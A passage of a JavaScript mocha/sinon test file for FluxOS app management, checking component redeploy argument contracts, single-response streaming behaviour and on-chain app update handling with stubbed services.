  describe('component redeploy argument contract tests', () => {
    // softUninstallComponent and hardUninstallComponent take (appName, appId, ...)
    // where appName is the BARE app name - they join it with the component's own
    // name to build the monitoring key - and appId is the component's docker id.
    // softUninstallComposedApp is the reference caller for both.
    //
    // Passing the joined name doubles the component into the monitoring key
    // (`web_web_myapp`), so the stop targets a monitor that does not exist and the
    // live one keeps sampling a container that is being removed. Passing a null id
    // reaches getAppIdentifier and throws on `null.startsWith` before any container
    // is looked up - upstream of dockerService's not-found guard - and on the soft
    // path that throw is answered by force-uninstalling the whole app and
    // broadcasting it to the network.
    //
    // Nothing else covers /apps/redeploycomponent: it has no harness suite, so
    // these arguments are only ever checked here.
    const composedSpec = {
      version: 4,
      name: 'myapp',
      description: 'my app',
      owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC',
      instances: 3,
      compose: [{
        name: 'web',
        description: 'web component',
        repotag: 'nginx:latest',
        ports: ['31000'],
        domains: [''],
        environmentParameters: [],
        commands: [],
        containerPorts: ['80'],
        containerData: '/data',
        cpu: 0.5,
        ram: 500,
        hdd: 5,
        tiered: false,
      }],
    };

    let globalState;
    let appUninstaller;
    let appInstaller;
    let appNetworkLinker;
    let generalService;
    let serviceHelper;

    beforeEach(() => {
      // the redeploy owes a component it takes down a new volume
      sinon.stub(appsRuntimeState, 'setVolumeOwed').resolves();
      /* eslint-disable global-require */
      globalState = require('../../ZelBack/src/services/utils/globalState');
      appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
      appInstaller = require('../../ZelBack/src/services/appLifecycle/appInstaller');
      appNetworkLinker = require('../../ZelBack/src/services/appLifecycle/appNetworkLinker');
      generalService = require('../../ZelBack/src/services/generalService');
      serviceHelper = require('../../ZelBack/src/services/serviceHelper');
      /* eslint-enable global-require */
      // A node past its acquisition window, which is what every redeploy below is
      // about. mayTearDownToRebuild declines while the gate is shut, and afterEach
      // closes it again.
      globalState.policyReady = true;

      sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(composedSpec);
      sinon.stub(serviceHelper, 'delay').resolves();
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      sinon.stub(appNetworkLinker, 'checkAppNetworkRequirements').resolves();
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      sinon.stub(appInstaller, 'installApplicationSoft').resolves();
      // The hard path reinstalls through registerAppLocally, which needs a
      // detectable Flux IP; the soft path builds its own install inline. It
      // answers an InstallOutcome, so a stub answering anything else - `true`
      // did - sends every test in here down the not-reinstalled branch, and the
      // success path they are written for is never reached.
      sinon.stub(appInstaller, 'registerAppLocally').resolves(InstallOutcome.INSTALLED);
      sinon.stub(appInstaller, 'verifyAndPullImage').resolves();
    });

    afterEach(() => {
      sinon.restore();
    });

    it('hard redeploy reinstalls the component as a step of the redeploy', async () => {
      sinon.stub(appUninstaller, 'hardUninstallComponent').resolves();
      sinon.stub(appUninstaller, 'removeAppLocally').resolves();

      await advancedWorkflows.hardRedeployComponent('myapp', 'web', null);

      sinon.assert.calledWith(
        appInstaller.registerAppLocally,
        sinon.match.any,
        sinon.match({ name: 'web' }),
        null,
        false,
        { parent: sinon.match({ key: 'myapp', type: 'redeploy' }), imagePulled: true },
      );
    });

    it('hard redeploy takes the component down owed a new volume', async () => {
      const hardUninstallComponent = sinon.stub(appUninstaller, 'hardUninstallComponent').resolves();
      sinon.stub(appUninstaller, 'removeAppLocally').resolves();

      await advancedWorkflows.hardRedeployComponent('myapp', 'web', null);

      sinon.assert.calledOnceWithMatch(hardUninstallComponent, 'myapp', 'fluxweb_myapp', sinon.match({ name: 'web' }), null, sinon.match.any, false, { owesVolume: true });
      sinon.assert.notCalled(appsRuntimeState.setVolumeOwed);
      sinon.assert.callOrder(hardUninstallComponent, appInstaller.registerAppLocally);
    });

    // Every install waits until the node knows whether it maps its ports through UPnP; a redeploy
    // that removed first would leave the component or the app down for that long.
    it('hard redeploy of a component leaves it running, and says so, while the node does not know whether it maps through UPnP', async () => {
      // eslint-disable-next-line global-require
      const upnpd = require('../../ZelBack/src/services/upnpd');
      sinon.stub(upnpd, 'upnpKnown').returns(false);
      const hardUninstallComponent = sinon.stub(appUninstaller, 'hardUninstallComponent').resolves();
      const res = { write: sinon.stub(), flush: sinon.stub() };

      await advancedWorkflows.hardRedeployComponent('myapp', 'web', res);

      sinon.assert.notCalled(hardUninstallComponent);
      sinon.assert.notCalled(appInstaller.registerAppLocally);
      sinon.assert.calledWithMatch(res.write, 'web_myapp was not redeployed: the node is not ready to install yet');
    });

    it('hard redeploy of an app the rebuild defers says the app is left as it is', async () => {
      // eslint-disable-next-line global-require
      const appRebuild = require('../../ZelBack/src/services/appLifecycle/appRebuild');
      sinon.stub(appRebuild, 'rebuildApp').resolves(InstallOutcome.DEFERRED);
      const res = { write: sinon.stub(), flush: sinon.stub() };

      await advancedWorkflows.hardRedeploy('myapp', res);

      sinon.assert.calledWithMatch(res.write, 'myapp was not redeployed: the node is not ready to install yet, and the app is left as it is');
    });

    it('soft redeploy tears down the component by its docker id, under the bare app name', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();

      await advancedWorkflows.softRedeployComponent('myapp', 'web', null);

      expect(softUninstallComponent.calledOnce).to.be.true;
      const [appNameArg, appIdArg, componentSpecArg] = softUninstallComponent.firstCall.args;
      expect(appNameArg, 'the bare app name - the callee joins the component itself').to.equal('myapp');
      expect(appIdArg, "the component's docker id").to.equal('fluxweb_myapp');
      expect(componentSpecArg.name).to.equal('web');
      expect(removeAppLocally.called, 'a successful component redeploy must not uninstall the app').to.be.false;
    });

    it('hard redeploy tears down the component by its docker id, under the bare app name', async () => {
      // The same contract on the hard path. hardUninstallComponent wraps its
      // remove in a .catch, so a wrong id is swallowed there and the teardown is
      // silently skipped rather than failing loudly - the arguments are the only
      // thing that decides whether the container is really torn down.
      const hardUninstallComponent = sinon.stub(appUninstaller, 'hardUninstallComponent').resolves();
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      // eslint-disable-next-line global-require
      const fluxEventBus = require('../../ZelBack/src/services/utils/fluxEventBus');
      const publishStub = sinon.stub(fluxEventBus, 'publish');

      await advancedWorkflows.hardRedeployComponent('myapp', 'web', null);

      expect(hardUninstallComponent.calledOnce).to.be.true;
      const [appNameArg, appIdArg, componentSpecArg] = hardUninstallComponent.firstCall.args;
      expect(appNameArg).to.equal('myapp');
      expect(appIdArg).to.equal('fluxweb_myapp');
      expect(componentSpecArg.name).to.equal('web');
      expect(removeAppLocally.called, 'a successful component redeploy must not uninstall the app').to.be.false;
      // And it was a successful one: the event is published on success only, so
      // this is what separates the claim above from the not-reinstalled branch,
      // which also happens not to uninstall.
      expect(
        publishStub.getCalls().filter((call) => call.args[0] === 'app:componentRedeployed'),
        'the success path was never reached, so the assertion above proves nothing',
      ).to.have.lengthOf(1);
    });
  });

  describe('component redeploy responds once tests', () => {
    // The endpoint streams its progress, so the body starts on the first
    // res.write and the status line is gone from that moment. A res.json after
    // it goes through setHeader and throws ERR_HTTP_HEADERS_SENT into the catch,
    // whose own res.json throws the same way - and that second throw escapes the
    // handler, so the caller's connection is destroyed rather than answered.
    // The 2026-09-03 fleet run saw exactly that: the component was replaced
    // correctly and the client still got `TypeError: terminated`.
    //
    // A res double of bare stubs cannot see this - res.json records the call and
    // returns - so the double below models what Express actually does.
    const composedSpec = {
      version: 4,
      name: 'myapp',
      description: 'my app',
      owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC',
      instances: 3,
      compose: [{
        name: 'web',
        description: 'web component',
        repotag: 'nginx:latest',
        ports: ['31000'],
        domains: [''],
        environmentParameters: [],
        commands: [],
        containerPorts: ['80'],
        containerData: '/data',
        cpu: 0.5,
        ram: 500,
        hdd: 5,
        tiered: false,
      }],
    };

    function streamingRes() {
      const res = {
        headersSent: false,
        written: [],
        ended: false,
        // A write to a closed response is the fatal half. Node reports it a tick
        // later as an `error` event on res, nothing in FluxOS listens for one, and
        // an unheard `error` reaches apiServer's uncaughtException handler, which
        // exits the process. It is recorded rather than thrown because the throw
        // production takes is asynchronous and would land in no test's stack.
        writesAfterEnd: [],
        setHeader: sinon.stub(),
        flush: sinon.stub(),
      };
      Object.defineProperty(res, 'writableEnded', { get: () => res.ended });
      res.write = sinon.spy((chunk) => {
        if (res.ended) {
          res.writesAfterEnd.push(chunk);
          return false;
        }
        res.headersSent = true;
        res.written.push(chunk);
        return true;
      });
      // A second end() is absorbed, which is why the response can be closed from
      // one place without the callers below it having to know whether it already is.
      res.end = sinon.spy(() => {
        res.ended = true;
      });
      res.json = sinon.spy(() => {
        if (res.headersSent) {
          const err = new Error('Cannot set headers after they are sent to the client');
          err.code = 'ERR_HTTP_HEADERS_SENT';
          throw err;
        }
        res.headersSent = true;
        res.ended = true;
      });
      return res;
    }

    let globalState;
    let appUninstaller;
    let appInstaller;
    let appNetworkLinker;
    let generalService;
    let serviceHelper;
    let verificationHelper;
    let fluxEventBus;
    let messageHelper;
    let req;

    beforeEach(() => {
      // the redeploy owes a component it takes down a new volume
      sinon.stub(appsRuntimeState, 'setVolumeOwed').resolves();
      /* eslint-disable global-require */
      globalState = require('../../ZelBack/src/services/utils/globalState');
      appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
      appInstaller = require('../../ZelBack/src/services/appLifecycle/appInstaller');
      appNetworkLinker = require('../../ZelBack/src/services/appLifecycle/appNetworkLinker');
      generalService = require('../../ZelBack/src/services/generalService');
      serviceHelper = require('../../ZelBack/src/services/serviceHelper');
      verificationHelper = require('../../ZelBack/src/services/verificationHelper');
      fluxEventBus = require('../../ZelBack/src/services/utils/fluxEventBus');
      messageHelper = require('../../ZelBack/src/services/messageHelper');
      /* eslint-enable global-require */
      // A node past its acquisition window, which is what every redeploy below is
      // about. mayTearDownToRebuild declines while the gate is shut, and afterEach
      // closes it again.
      globalState.policyReady = true;
      globalState.restoreInProgress = [];

      req = { params: { appname: 'myapp', component: 'web' }, query: {}, headers: {} };

      sinon.stub(verificationHelper, 'verifyPrivilege').resolves(true);
      sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(composedSpec);
      sinon.stub(serviceHelper, 'delay').resolves();
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      sinon.stub(appNetworkLinker, 'checkAppNetworkRequirements').resolves();
      sinon.stub(appInstaller, 'installApplicationSoft').resolves();
      sinon.stub(appInstaller, 'verifyAndPullImage').resolves();
      sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      // endResponse defaults to true and the redeploy's own catch passes it, so
      // the teardown closes the response the endpoint opened. That is the
      // sequence a stub that only resolves() removes.
      sinon.stub(appUninstaller, 'removeAppLocally').callsFake(async (app, response, force, endResponse = true) => {
        if (response && endResponse) response.end();
      });
    });

    afterEach(() => {
      sinon.restore();
    });

    it('answers a successful component redeploy through the stream and never a second time', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      expect(res.write.called, 'the progress stream is the response').to.be.true;
      expect(res.json.called, 'the stream already sent the headers - a res.json here throws').to.be.false;
    });

    // A specification the node cannot take is answered before anything comes down.
    it('answers a specification the node cannot take, and takes nothing down', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').rejects(new Error('Insufficient RAM on Flux Node to spawn an application'));
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      sinon.assert.notCalled(appUninstaller.softUninstallComponent);
      const answered = [...res.written, ...res.json.getCalls().map((call) => JSON.stringify(call.args[0]))].join('\n');
      expect(answered, 'the caller is told why').to.include('Insufficient RAM');
      expect(res.ended, 'a caller left waiting on a response nothing will close').to.be.true;
      expect(res.writesAfterEnd, 'a write to a closed response exits the node').to.be.empty;
    });

    // The response has one owner: the handler that opened it. Everything below
    // writes progress into it and none of them decide it is over - which is what
    // makes a write from the handler's own catch safe.
    it('never writes to a response the teardown already closed', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').rejects(new Error('Insufficient RAM on Flux Node to spawn an application'));
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      expect(res.writesAfterEnd, 'ERR_STREAM_WRITE_AFTER_END reaches apiServer and exits the process').to.be.empty;
      expect(res.ended, 'the caller must be answered, not left on an open stream').to.be.true;
    });

    // Four guards refuse the redeploy while another operation holds the node, and
    // each one writes its warning and returns. Nothing below them closes the
    // response, so the endpoint has to.
    it('closes the stream when the redeploy is refused because a removal of the app is under way', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      operationRegistry.submit(req.params.appname, 'remove', () => new Promise(() => {}));
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);
      operationRegistry.clear();

      expect(res.written.join(''), 'the refusal is the answer').to.include(`Refused: a removal of ${req.params.appname} is in progress`);
      expect(res.ended, 'an unclosed response holds the socket until requestTimeout, two hours').to.be.true;
    });

    // A failed component install returns normally. Reporting a redeploy off the
    // absence of a throw announces a component that is not there - and this is
    // the one event that says a single component was replaced, so nothing else
    // contradicts it.
    it('does not report a component redeploy that never reinstalled the component', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      appInstaller.installApplicationSoft.rejects(new Error('Error pulling image'));
      const publish = sinon.stub(fluxEventBus, 'publish');
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      const redeployed = publish.getCalls().filter((call) => call.args[0] === 'app:componentRedeployed');
      expect(redeployed, 'the install failed - nothing was redeployed').to.be.empty;
    });

    it('leaves the app installed when the component does not come back, and asks the reconciler to recreate it', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      appInstaller.installApplicationSoft.rejects(new Error('Error pulling image'));
      const enqueue = sinon.stub(appReconciler, 'enqueue');
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      sinon.assert.calledWith(enqueue, 'web_myapp');
      expect(res.writesAfterEnd, 'ERR_STREAM_WRITE_AFTER_END reaches apiServer and exits the process').to.be.empty;
    });

    // The section-2 race: the reconciler starts the same component the removal is
    // tearing down, so the teardown throws part way. Doing nothing to the app is
    // right - it is not known to be down and the reconciler converges it - but
    // doing nothing to the CALLER closes the stream on a progress line, so a
    // redeploy that never happened answers 200 and reads as one that did.
    it('tells the caller when a redeploy failed during removal and was left alone', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      appUninstaller.softUninstallComponent.rejects(new Error('Cannot read properties of null'));
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      // The removal that failed is ONE component's. Uninstalling the whole app
      // here - forced, and broadcast to the network - takes every other
      // component with it over a failure that is usually the reconciler having
      // got there first.
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      // Either channel is fine - before anything is written the status line is
      // still ours, after that the envelope goes into the stream. What is not
      // fine is neither, which closes on a progress line and reads as success.
      const answered = res.written.join('') + JSON.stringify(res.json.args);
      expect(answered, 'the caller must be told the redeploy did not happen').to.match(/error/i);
      expect(res.ended, 'and the response must still be closed').to.be.true;
      expect(res.writesAfterEnd).to.be.empty;
    });

    // The hard path force-uninstalls the app for the same reason and has the
    // same answer. It is reached only with force=true, so the soft test above
    // says nothing about it.
    it('leaves the app alone when a hard component redeploy fails during removal', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      // appDockerRemove's shape when the reconciler recreates the container the
      // teardown is removing, which is the failure this gate exists for.
      sinon.stub(appUninstaller, 'hardUninstallComponent').rejects(new Error('Container fluxweb_myapp not found'));
      req.params.force = 'true';
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      const answered = res.written.join('') + JSON.stringify(res.json.args);
      expect(answered, 'the caller must be told the redeploy did not happen').to.match(/error/i);
      expect(res.ended, 'and the response must still be closed').to.be.true;
      expect(res.writesAfterEnd).to.be.empty;
    });

    it('does not uninstall the app when the step after a soft component removal cannot read the database', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').rejects(new MongoNetworkTimeoutError('connection timed out'));
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      expect(res.writesAfterEnd).to.be.empty;
    });

    it('does not uninstall the app when the step after a hard component removal cannot read the database', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').rejects(new MongoNetworkTimeoutError('connection timed out'));
      sinon.stub(appUninstaller, 'hardUninstallComponent').resolves();
      req.params.force = 'true';
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      expect(res.writesAfterEnd).to.be.empty;
    });

    // A component that came down and a failure after it: the app stays
    // installed, and the component is the reconciler's.
    it('removes nothing when the component came down and did not come back, and asks the reconciler', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      appInstaller.installApplicationSoft.rejects(new Error('Not enough space on device'));
      const enqueue = sinon.stub(appReconciler, 'enqueue');
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      sinon.assert.calledWith(enqueue, 'web_myapp');
    });

    // The same failure once the stream has started, which is the shape that went
    // silent: headers are gone, so an answer can only go into the stream, and the
    // path that decided to leave the app alone returned without writing one.
    it('tells the caller after progress has already been streamed', async () => {
      // The install fails without throwing - softInstallComponent answers
      // FAILED - so this takes the path that RETURNS rather than the catch. That
      // is the one that went silent, and a test driving a throw instead would
      // pass whether or not it was fixed.
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      appInstaller.installApplicationSoft.rejects(new Error('Error pulling image'));
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      expect(res.written.length, 'progress was streamed, so the status line is gone').to.be.above(0);
      expect(res.json.called, 'headers cannot be sent once the body has started').to.be.false;
      expect(res.written.join(''), 'the last word must name the failure').to.include('was not reinstalled');
      expect(res.ended).to.be.true;
    });

    // force=true, which nothing else here drives. The hard path reinstalls through
    // registerAppLocally, and a caller judges the redeploy by the envelope the
    // stream closes on - the rule this suite pins elsewhere - so it must name the
    // failure, whatever the installer wrote before it.
    it('does not end a failed hard redeploy on the teardown\'s success message', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').resolves();
      sinon.stub(appUninstaller, 'hardUninstallComponent').resolves();
      sinon.stub(appInstaller, 'registerAppLocally').callsFake(async (spec, component, response) => {
        if (response) {
          response.write(serviceHelper.ensureString(
            messageHelper.createSuccessMessage('Removal step done. Result: Flux App myapp was successfuly removed'),
          ));
        }
        return InstallOutcome.FAILED;
      });
      req.params.force = 'true';
      const res = streamingRes();

      await advancedWorkflows.redeployComponentAPI(req, res);

      const tail = res.written[res.written.length - 1];
      expect(tail, 'the last envelope is what a caller judges the redeploy on').to.include('was not reinstalled');
      expect(tail, 'a destroyed app must not be reported as a removal that succeeded').to.not.include('successfuly removed');
      expect(res.writesAfterEnd, 'the outcome must not land in a response already closed').to.be.empty;
    });
  });

  // The API paths are driven by an operator. This one runs by itself, on every
  // on-chain component spec change, and it takes the same two arguments.
  describe('applyAppUpdate component argument contract tests', () => {
    // Each installed app's update, in turn, read as the rollout finds them.
    const updateInstalledApps = async () => {
      const rows = await dbHelper.findInDatabase({}, 'zelappsinformation', {}, {});
      for (const row of rows) {
        // eslint-disable-next-line no-await-in-loop
        await advancedWorkflows.applyAppUpdate(row.name);
      }
    };
    const installedApp = {
      version: 4,
      name: 'myapp',
      hash: 'oldhash',
      owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC',
      compose: [{
        name: 'web', repotag: 'nginx:1.0', ports: ['31000'], domains: [''],
        environmentParameters: [], commands: [], containerPorts: ['80'],
        containerData: '/data', cpu: 0.5, ram: 500, hdd: 5,
      }],
    };
    // Same hdd, so the change takes the soft branch; a different repotag is what
    // makes it a change at all.
    const newSpec = {
      ...installedApp,
      hash: 'newhash',
      compose: [{ ...installedApp.compose[0], repotag: 'nginx:2.0' }],
    };

    let appUninstaller;
    let generalService;
    let serviceHelper;
    let globalState;
    let imageManager;
    let policyBefore;

    beforeEach(() => {
      /* eslint-disable global-require */
      appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
      generalService = require('../../ZelBack/src/services/generalService');
      serviceHelper = require('../../ZelBack/src/services/serviceHelper');
      globalState = require('../../ZelBack/src/services/utils/globalState');
      imageManager = require('../../ZelBack/src/services/appSecurity/imageManager');
      /* eslint-enable global-require */
      // These are about the pass lock and the teardown arguments, so the node has
      // the policy the redeploy needs. The gate itself is exercised below.
      policyBefore = globalState.policyReady;
      globalState.policyReady = true;

      sinon.stub(generalService, 'checkSynced').resolves(true);
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      sinon.stub(serviceHelper, 'delay').resolves();
      sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
      sinon.stub(dbHelper, 'findInDatabase').resolves([installedApp]);
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(newSpec);
      sinon.stub(dbHelper, 'updateOneInDatabase').resolves({ acknowledged: true });
      // The node can take the new specification unless a test says otherwise.
      sinon.stub(appInstaller, 'checkAppRequirements').resolves(true);
      // And pull every image it installs.
      sinon.stub(appInstaller, 'verifyAndPullImage').resolves();
      sinon.stub(appsRuntimeState, 'setVolumeOwed').resolves();
      // A volume whose size the update changes takes the new size unless a test says otherwise.
      sinon.stub(volumeService, 'checkResize').resolves({ fits: true, refusal: null });
      sinon.stub(volumeService, 'resizeVolume').resolves('grown');
      // By the size its image has, as installed, unless a test says otherwise.
      sinon.stub(volumeService, 'wouldShrink').resolves(false);
      sinon.stub(appsRuntimeState, 'setResizeOwed').resolves();
      sinon.stub(appsRuntimeState, 'getResizeOwed').resolves(null);
    });

    afterEach(() => {
      operationRegistry.clear();
      unrunnableSpecifications.clear();
      sinon.restore();
      globalState.policyReady = policyBefore;
    });

    // AN OWNER TRANSFER CHANGES NOTHING THE SPEC COMPARISON LOOKS AT - owner is deleted
    // from both sides of it - so it takes the branch that writes the record and
    // redeploys nothing. Nothing on that branch judges what it wrote: the installer
    // judges what it installs, and this installs nothing, so an owner the network
    // refuses holds the application until something unrelated sweeps the node.
    it('asks the sweep about an application whose record it rewrote without redeploying', async () => {
      const requestComplianceSweep = sinon.stub(imageManager, 'requestComplianceSweep').resolves();
      dbHelper.findOneInDatabase.resolves({
        ...installedApp, hash: 'newhash', owner: '1NSJC2wKfKjbTuy8dbwmWSpJim7XzaAAoT',
      });

      await updateInstalledApps();

      sinon.assert.calledOnce(requestComplianceSweep);
      expect([...requestComplianceSweep.firstCall.args[0]]).to.deep.equal(['myapp']);
    });

    // A released name registered again by someone else must not inherit the
    // previous owner's install: the expiry sweep removes it, and a node that was
    // catching up skipped that sweep.
    it('removes, with its data, an install whose name was registered again by another owner after its term ended', async () => {
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves('removed');
      const requestComplianceSweep = sinon.stub(imageManager, 'requestComplianceSweep').resolves();
      dbHelper.findInDatabase.resolves([{ ...installedApp, height: 100, expire: 1000 }]);
      dbHelper.findOneInDatabase.resolves({
        ...installedApp, hash: 'newhash', owner: '1NSJC2wKfKjbTuy8dbwmWSpJim7XzaAAoT', height: 5000,
      });
      const newOwner = '1NSJC2wKfKjbTuy8dbwmWSpJim7XzaAAoT';
      sinon.stub(registryManager, 'appMessagesThatCount').resolves([
        { type: 'fluxappregister', height: 100, appSpecifications: { owner: installedApp.owner, expire: 1000 } },
        { type: 'fluxappregister', height: 4000, appSpecifications: { owner: newOwner, expire: 1000 } },
      ]);

      await updateInstalledApps();

      // announced, since peers still list this node for the name, and run as a
      // step of the pass's redeploy of the app
      sinon.assert.calledOnceWithExactly(removeAppLocally, 'myapp', null, true, false, true, { parent: sinon.match({ key: 'myapp', type: 'redeploy' }) });
      sinon.assert.notCalled(dbHelper.updateOneInDatabase);
      sinon.assert.notCalled(requestComplianceSweep);
    });

    it('leaves an app another operation holds for a later pass, which brings it up to date once it is free', async () => {
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves('removed');
      sinon.stub(imageManager, 'requestComplianceSweep').resolves();
      dbHelper.findInDatabase.resolves([{ ...installedApp, height: 100, expire: 1000 }]);
      const newOwner = '1NSJC2wKfKjbTuy8dbwmWSpJim7XzaAAoT';
      dbHelper.findOneInDatabase.resolves({
        ...installedApp, hash: 'newhash', owner: newOwner, height: 5000,
      });
      sinon.stub(registryManager, 'appMessagesThatCount').resolves([
        { type: 'fluxappregister', height: 100, appSpecifications: { owner: installedApp.owner, expire: 1000 } },
        { type: 'fluxappregister', height: 4000, appSpecifications: { owner: newOwner, expire: 1000 } },
      ]);
      const backup = operationRegistry.acquire('myapp', 'backup', 'test');

      await updateInstalledApps();

      sinon.assert.notCalled(removeAppLocally);
      operationRegistry.release('myapp', backup);
      await updateInstalledApps();
      sinon.assert.calledOnce(removeAppLocally);
    });

    it('keeps the install of a transfer this node missed, updated again after the installed term ended', async () => {
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves('removed');
      const newOwner = '1NSJC2wKfKjbTuy8dbwmWSpJim7XzaAAoT';
      dbHelper.findInDatabase.resolves([{ ...installedApp, height: 100, expire: 1000 }]);
      dbHelper.findOneInDatabase.resolves({
        ...installedApp, hash: 'newhash', owner: newOwner, height: 5000,
      });
      sinon.stub(registryManager, 'appMessagesThatCount').resolves([
        { type: 'fluxappregister', height: 100, appSpecifications: { owner: installedApp.owner, expire: 100000 } },
        { type: 'fluxappupdate', height: 500, appSpecifications: { owner: newOwner, expire: 100000 } },
        { type: 'fluxappupdate', height: 5000, appSpecifications: { owner: newOwner, expire: 100000 } },
      ]);

      await updateInstalledApps();

      sinon.assert.notCalled(removeAppLocally);
    });

    it('keeps the install of an owner transfer that lands inside the term it renews', async () => {
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves('removed');
      dbHelper.findInDatabase.resolves([{ ...installedApp, height: 100, expire: 1000 }]);
      dbHelper.findOneInDatabase.resolves({
        ...installedApp, hash: 'newhash', owner: '1NSJC2wKfKjbTuy8dbwmWSpJim7XzaAAoT', height: 500,
      });

      await updateInstalledApps();

      sinon.assert.notCalled(removeAppLocally);
      sinon.assert.calledOnce(dbHelper.updateOneInDatabase);
    });

    it('hands the uninstall of a v3 app its container identifier and the monitor to stop', async () => {
      const { stopAppMonitoring } = require('../../ZelBack/src/services/appManagement/appInspector');
      const dockerService = require('../../ZelBack/src/services/dockerService');
      const v3 = {
        version: 3, name: 'myapp', hash: 'oldhash', owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC', hdd: 5, repotag: 'nginx:1.0',
      };
      dbHelper.findInDatabase.resolves([v3]);
      dbHelper.findOneInDatabase.resolves({ ...v3, hash: 'newhash', repotag: 'nginx:2.0' });
      const soft = sinon.stub(appUninstaller, 'softUninstallApplication').resolves();
      // eslint-disable-next-line global-require
      const install = sinon.stub(require('../../ZelBack/src/services/appLifecycle/appInstaller'), 'installApplicationSoft').resolves();

      await updateInstalledApps();

      // the install stops when a removal stops the pass's redeploy of the app, and
      // uses the image pulled before the app came down
      sinon.assert.calledWith(install, sinon.match.any, 'myapp', false, null, sinon.match.any, { signal: sinon.match.instanceOf(AbortSignal), imagePulled: true });
      sinon.assert.calledOnce(soft);
      expect(soft.firstCall.args[1]).to.equal(dockerService.getAppIdentifier('myapp'));
      expect(soft.firstCall.args[4]).to.equal(stopAppMonitoring);
    });

    describe('a version 3 app', () => {
      // eslint-disable-next-line global-require
      const appInstallerModule = require('../../ZelBack/src/services/appLifecycle/appInstaller');
      // eslint-disable-next-line global-require
      const upnpdModule = require('../../ZelBack/src/services/upnpd');
      const v3 = {
        version: 3, name: 'myapp', hash: 'oldhash', owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC', hdd: 5, repotag: 'nginx:1.0',
      };
      let softUninstall;
      let hardUninstall;
      let softInstall;
      let hardInstall;

      beforeEach(() => {
        dbHelper.findInDatabase.resolves([v3]);
        softUninstall = sinon.stub(appUninstaller, 'softUninstallApplication').resolves();
        hardUninstall = sinon.stub(appUninstaller, 'hardUninstallApplication').resolves();
        softInstall = sinon.stub(appInstallerModule, 'installApplicationSoft').resolves();
        hardInstall = sinon.stub(appInstallerModule, 'installApplicationHard').resolves();
        sinon.stub(upnpdModule, 'upnpKnown').returns(true);
      });

      it('pulls its new image while it runs, before it comes down', async () => {
        dbHelper.findOneInDatabase.resolves({ ...v3, hash: 'newhash', repotag: 'nginx:2.0' });

        await updateInstalledApps();

        sinon.assert.calledWithMatch(appInstallerModule.verifyAndPullImage, { repotag: 'nginx:2.0' }, 'myapp', false);
        sinon.assert.callOrder(appInstallerModule.checkAppRequirements, appInstallerModule.verifyAndPullImage, softUninstall, softInstall);
      });

      it('declines an update whose image has no build for this node, touching nothing, and marks it unrunnable', async () => {
        dbHelper.findOneInDatabase.resolves({ ...v3, hash: 'newhash', repotag: 'nginx:2.0' });
        appInstallerModule.verifyAndPullImage.rejects(new appInstallerModule.ImageUnsupportedError('Architecture amd64 not supported by nginx:2.0'));

        await updateInstalledApps();

        sinon.assert.notCalled(softUninstall);
        sinon.assert.notCalled(hardUninstall);
        sinon.assert.notCalled(dbHelper.updateOneInDatabase);
